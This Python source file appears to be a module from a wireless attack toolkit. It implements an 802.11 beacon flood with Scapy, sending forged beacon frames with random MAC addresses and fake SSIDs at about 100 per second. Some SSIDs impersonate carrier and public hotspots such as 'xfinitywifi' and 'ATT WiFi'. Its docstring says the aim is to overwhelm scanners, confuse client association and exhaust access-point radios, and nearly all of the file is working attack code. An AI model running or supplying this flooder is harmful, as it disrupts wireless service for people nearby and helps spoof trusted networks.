"""
802.11 Beacon Flood — fill the airwaves with fake SSIDs.

Broadcasts hundreds of 802.11 Beacon frames per second, each
advertising a different (or configurable) SSID. Effects:
  - Overwhelms WiFi scanner displays
  - Confuses client association logic
  - Can cause 2.4/5 GHz radio exhaustion on some APs
  - Effective probe for monitoring detection systems

Requires monitor mode on the wireless interface.
"""

from __future__ import annotations

import asyncio
import os
import random
import string
import time
from pathlib import Path
from typing import List, Optional, TYPE_CHECKING

from rich.console import Console
from rich.live import Live
from rich.table import Table
from rich.panel import Panel
from rich import box

if TYPE_CHECKING:
    from core.session import Session

console = Console()

# Default SSID lists for humour/evasion
_FUNNY_SSIDS = [
    "FBI Surveillance Van #4",
    "Not A FBI Van",
    "Definitely Not Skynet",
    "Pretty Fly for a WiFi",
    "The LAN Before Time",
    "I Am Not A Router",
    "Bill Wi the Science Fi",
    "router virus.exe",
    "Loading...",
    "PWNED_BY_SPOOF_TOOLKIT",
    "Virus.exe",
    "FreePublicWifi",
    "xfinitywifi",
    "Google Starbucks",
    "ATT WiFi",
    "Netgear",
]


class BeaconFlood:
    """
    802.11 Beacon Flood attack.

    Sends crafted Beacon frames rapidly on a monitor-mode interface.
    Each beacon advertises a fake SSID, making the spectrum appear
    populated with hundreds of nonexistent access points.

    SSIDs can be:
    - random     : random 8-char alphanumeric names
    - list       : provided list of specific SSIDs
    - funny      : built-in humorous list
    - sequential : SSID_000 through SSID_999
    - wordlist   : loaded from a file
    """

    def __init__(self, session: "Session") -> None:
        self.session     = session
        self._stop_event = asyncio.Event()
        self.ssid_mode: str = "random"   # random | list | funny | sequential | wordlist
        self.ssid_list: List[str] = []
        self.wordlist_path: str = ""
        self.channel: int = 6
        self.interval: float = 0.01   # seconds between beacons (100/s default)
        self.randomize_bssid: bool = True
        self.fake_bssid: str = ""     # fixed BSSID if not randomizing
        self._sent: int = 0
        self._ssids: List[str] = []

    # ── Public API ─────────────────────────────────────────────────────────

    async def start(self) -> None:
        s = self.session
        iface = s.monitor_iface or s.iface

        self._build_ssid_list()
        if not self._ssids:
            console.print("  [red]No SSIDs configured[/red]")
            return

        if "beacon_flood" not in s.attacks_run:
            s.attacks_run.append("beacon_flood")

        console.print(f"\n  [bold yellow]Beacon Flood[/bold yellow]")
        console.print(f"  Interface:    [white]{iface}[/white]")
        console.print(f"  Mode:         [white]{self.ssid_mode}[/white]")
        console.print(f"  SSIDs loaded: [white]{len(self._ssids)}[/white]")
        console.print(f"  Channel:      [white]{self.channel}[/white]")
        console.print(f"  Rate:         [white]~{int(1/self.interval)}/s[/white]\n")

        await self._set_channel(iface, self.channel)

        try:
            await self._flood_loop(iface)
        finally:
            s.log_event(f"Beacon flood done — {self._sent} frames on ch{self.channel}")
            console.print(f"\n  [cyan]Beacon frames sent: {self._sent:,}[/cyan]")

    async def stop(self) -> None:
        self._stop_event.set()

    # ── Flood Loop ─────────────────────────────────────────────────────────

    async def _flood_loop(self, iface: str) -> None:
        loop = asyncio.get_event_loop()
        ssid_iter = 0
        batch_size = 10  # send 10 beacons per executor call

        while not self._stop_event.is_set():
            ssids_batch = [
                self._ssids[(ssid_iter + i) % len(self._ssids)]
                for i in range(batch_size)
            ]
            ssid_iter = (ssid_iter + batch_size) % len(self._ssids)

            await loop.run_in_executor(
                None, self._send_beacon_batch, iface, ssids_batch
            )
            self._sent += batch_size
            self.session.stats.beacon_sent += batch_size

            try:
                await asyncio.wait_for(
                    asyncio.shield(self._stop_event.wait()),
                    timeout=self.interval * batch_size,
                )
            except asyncio.TimeoutError:
                pass

    def _send_beacon_batch(self, iface: str, ssids: List[str]) -> None:
        """Build and send a batch of beacon frames (executor thread)."""
        try:
            from scapy.all import RadioTap, Dot11, Dot11Beacon, Dot11Elt, sendp

            frames = []
            for ssid in ssids:
                bssid = (
                    self._random_mac()
                    if self.randomize_bssid or not self.fake_bssid
                    else self.fake_bssid
                )

                frame = (
                    RadioTap()
                    / Dot11(
                        type=0,      # management
                        subtype=8,   # beacon
                        addr1="ff:ff:ff:ff:ff:ff",
                        addr2=bssid,
                        addr3=bssid,
                    )
                    / Dot11Beacon(cap="ESS+privacy")
                    / Dot11Elt(ID="SSID",       info=ssid.encode())
                    / Dot11Elt(ID="Rates",      info=b"\x82\x84\x8b\x96\x0c\x12\x18\x24")
                    / Dot11Elt(ID="DSset",      info=bytes([self.channel]))
                    / Dot11Elt(ID="RSNinfo",    info=b"\x01\x00\x00\x0f\xac\x04\x01\x00"
                                                      b"\x00\x0f\xac\x04\x01\x00\x00\x0f"
                                                      b"\xac\x02\x0c\x00")
                )
                frames.append(frame)

            sendp(frames, iface=iface, verbose=False, inter=0)

        except ImportError:
            console.print("  [red]Scapy 802.11 layers not available[/red]")
            self._stop_event.set()
        except Exception as e:
            console.print(f"  [dim]Beacon error: {e}[/dim]")

    # ── SSID List Building ─────────────────────────────────────────────────

    def _build_ssid_list(self) -> None:
        if self.ssid_mode == "funny":
            self._ssids = list(_FUNNY_SSIDS)

        elif self.ssid_mode == "list" and self.ssid_list:
            self._ssids = list(self.ssid_list)

        elif self.ssid_mode == "sequential":
            self._ssids = [f"SSID_{i:04d}" for i in range(1000)]

        elif self.ssid_mode == "wordlist" and self.wordlist_path:
            try:
                p = Path(self.wordlist_path)
                self._ssids = [l.strip() for l in p.read_text().splitlines() if l.strip()]
                console.print(f"  [green]✓ Loaded {len(self._ssids)} SSIDs from wordlist[/green]")
            except Exception as e:
                console.print(f"  [yellow]Wordlist load error: {e}[/yellow]")
                self._ssids = self._gen_random(100)

        else:  # random
            self._ssids = self._gen_random(500)

    @staticmethod
    def _gen_random(count: int) -> List[str]:
        chars = string.ascii_letters + string.digits
        return ["".join(random.choices(chars, k=random.randint(4, 16))) for _ in range(count)]

    @staticmethod
    def _random_mac() -> str:
        """Generate a random locally-administered MAC."""
        b = [random.randint(0, 255) for _ in range(6)]
        b[0] = (b[0] & 0xFE) | 0x02  # locally administered, unicast
        return ":".join(f"{x:02x}" for x in b)

    async def _set_channel(self, iface: str, channel: int) -> None:
        try:
            proc = await asyncio.create_subprocess_shell(
                f"iw dev {iface} set channel {channel}",
                stdout=asyncio.subprocess.DEVNULL,
                stderr=asyncio.subprocess.DEVNULL,
            )
            await proc.wait()
        except Exception:
            pass
